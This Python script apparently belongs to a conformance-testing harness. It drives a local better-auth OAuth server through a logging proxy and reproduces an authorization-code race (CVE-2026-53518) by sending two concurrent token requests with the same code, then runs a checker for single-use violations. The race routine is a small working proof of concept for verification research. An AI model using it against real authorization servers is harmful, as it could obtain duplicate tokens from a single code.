#!/usr/bin/env python3
"""One run of the better-auth A9 case (CVE-2026-53518, I14): Logger proxy + login + Checker.
Conforming: login, then ONE authorization_code token request (normal redemption).
Attack (the advisory's condition): login, then TWO concurrent token requests that present the SAME
authorization code (non-atomic find-then-delete race). Each request is otherwise valid
(client_secret + PKCE code_verifier). On the affected release both may be answered with tokens, which
violates I14 (single-use code); on the fixed release the atomic claim lets only one succeed.
usage: run_race.py <env.json> <logger jar> <model.json> <label> <as_port> <mode> <n>
User-Agent -> listener UA; the Client (and the two racing token requests) -> listener CL.
A new user is registered per run; passwords/secrets come from env.json and are never written here."""
import base64, hashlib, http.cookiejar, json, os, re, secrets, socket, subprocess, sys, threading, time
import urllib.error, urllib.parse, urllib.request
HERE = os.path.dirname(os.path.abspath(__file__))
REDIRECT = "http://localhost:12219/cb"
UA, CL = 12212, 12213


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def opener(port, jar=None):
    hs = [urllib.request.ProxyHandler({"http": f"http://127.0.0.1:{port}"}), NoRedirect()]
    if jar is not None:
        hs.append(urllib.request.HTTPCookieProcessor(jar))
    return urllib.request.build_opener(*hs)


def call(op, url, data=None, headers=None):
    r = urllib.request.Request(url, data=data, headers=headers or {}, method="POST" if data is not None else "GET")
    try:
        x = op.open(r, timeout=30)
        return x.status, x.headers, x.read().decode("utf8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.headers, e.read().decode("utf8", "replace")


def config(as_port):
    base = f"localhost:{as_port}"
    form = ["application/x-www-form-urlencoded"]
    return {"protocol": "OIDC", "sessionId": "runA9-better-auth", "webapp": "", "eventLog": "events.jsonl",
            "keepAnomalous": True, "defaultSource": "User-Agent", "listeners": {str(UA): "User-Agent", str(CL): "Client"},
            "endpoints": [{"actor": "AS", "host": base, "path": "/api/auth/sign-up/email", "methods": ["POST"]},
                          {"actor": "AS", "host": base, "path": "/api/auth/oauth2/authorize", "methods": ["GET"]},
                          {"actor": "AS", "host": base, "path": "/api/auth/oauth2/token", "methods": ["POST"], "contentTypes": form}],
            "labels": [{"label": "LoginInit", "generic": "Request", "path": "/api/auth/sign-up/email"},
                       {"label": "AuthRequest", "generic": "Request", "path": "/api/auth/oauth2/authorize",
                        "mandatoryParams": ["response_type", "client_id", "redirect_uri"]},
                       {"label": "AuthResponse", "generic": "Response", "path": "/api/auth/oauth2/authorize", "requiredParams": ["code"]},
                       {"label": "TokenRequest", "generic": "Request", "path": "/api/auth/oauth2/token", "mandatoryParams": ["grant_type"]},
                       {"label": "TokenResponse", "generic": "Response", "path": "/api/auth/oauth2/token", "mandatoryParams": ["access_token"]}],
            "redact": ["code", "access_token", "id_token", "refresh_token", "client_secret", "client_assertion", "password", "code_verifier", "token"],
            "metadata": ["response_type", "client_id", "redirect_uri", "scope", "state", "code", "code_challenge",
                         "code_challenge_method", "code_verifier", "grant_type", "client_secret", "client_assertion", "Authorization",
                         "access_token", "refresh_token", "token_type", "error", "error_description", "Location"]}


def port_open(port):
    s = socket.socket(); s.settimeout(0.3)
    try:
        s.connect(("127.0.0.1", port)); return True
    except OSError:
        return False
    finally:
        s.close()


def drive(env, as_port, mode):
    base = f"http://localhost:{as_port}"
    ua = opener(UA, http.cookiejar.CookieJar())
    steps = []
    email = "u" + secrets.token_hex(5) + "@example.invalid"
    st, _, _ = call(ua, base + "/api/auth/sign-up/email", json.dumps({"email": email, "password": env["USER_PW"], "name": "U"}).encode(),
                    {"Content-Type": "application/json", "Origin": base})
    steps.append(["sign-up", st])
    verifier = secrets.token_urlsafe(32)
    challenge = base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).rstrip(b"=").decode()
    q = urllib.parse.urlencode({"client_id": env["CLIENT_ID"], "redirect_uri": REDIRECT, "response_type": "code", "scope": "openid",
                                "state": secrets.token_hex(8), "code_challenge": challenge, "code_challenge_method": "S256"})
    st, h, _ = call(ua, base + "/api/auth/oauth2/authorize?" + q)
    steps.append(["authorize", st])
    code = urllib.parse.unquote(re.search(r"[?&]code=([^&]+)", h.get("Location", "")).group(1))
    fields = {"grant_type": "authorization_code", "code": code, "redirect_uri": REDIRECT, "client_id": env["CLIENT_ID"],
              "client_secret": env["CLIENT_SECRET"], "code_verifier": verifier}
    body = urllib.parse.urlencode(fields).encode()
    hdr = {"Content-Type": "application/x-www-form-urlencoded"}

    def one_token(idx, results):
        cl = opener(CL)
        st, _, b = call(cl, base + "/api/auth/oauth2/token", body, hdr)
        try:
            j = json.loads(b)
        except ValueError:
            j = {}
        results[idx] = [st, "token_issued" if "access_token" in j else "no_token", j.get("error", "")]

    if mode == "conforming":
        res = {}
        one_token(0, res)
        steps.append(["token", res[0][0], res[0][1], res[0][2]])
    else:  # attack: two concurrent token requests with the SAME code
        res = {}
        ts = [threading.Thread(target=one_token, args=(i, res)) for i in range(2)]
        for t in ts:
            t.start()
        for t in ts:
            t.join()
        for i in range(2):
            steps.append([f"token-race-{i}", res[i][0], res[i][1], res[i][2]])
    return {"mode": mode, "steps": steps}


def main():
    envf, jar, model, label, as_port, mode, n = sys.argv[1:8]
    jar = os.path.abspath(jar); model = os.path.abspath(model)
    env = json.load(open(envf))
    run = os.path.join(HERE, "runs", f"{label}-{mode}-{n}")
    os.makedirs(run, exist_ok=True)
    json.dump(config(int(as_port)), open(os.path.join(run, "config.json"), "w"), indent=1)
    log = open(os.path.join(os.path.dirname(envf), f"proxy-{label}-{mode}-{n}.log"), "w")
    proxy = subprocess.Popen(["java", "-cp", jar, "eu.fbk.msclogger.StandaloneProxy", "config.json"], cwd=run, stdout=log, stderr=subprocess.STDOUT)
    try:
        for _ in range(150):
            if port_open(UA) and port_open(CL):
                break
            time.sleep(0.1)
        else:
            raise SystemExit("proxy did not start")
        summary = drive(env, int(as_port), mode)
        json.dump(summary, open(os.path.join(run, "driver-summary.json"), "w"))
        time.sleep(1.0)
    finally:
        proxy.terminate(); proxy.wait(timeout=20); log.close()
        for _ in range(50):
            if not port_open(UA):
                break
            time.sleep(0.1)
    ev = open(os.path.join(run, "events.jsonl")).read()
    assert env["CLIENT_SECRET"] not in ev and env["USER_PW"] not in ev and "eyJ" not in ev, "a secret reached the event log"
    subprocess.run(["java", "-cp", jar, "eu.fbk.msclogger.conformance.Checker", model, "events.jsonl", "--json", "checker-report.json"],
                   cwd=run, stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)
    rep = json.load(open(os.path.join(run, "checker-report.json")))[0]
    print(os.path.basename(run), summary["steps"][-1], sorted({v["code"] for v in rep.get("violations", [])}),
          {c["id"]: c["status"] for c in rep["constraints"] if c["id"] in ("I14", "I15")}, flush=True)


if __name__ == "__main__":
    main()
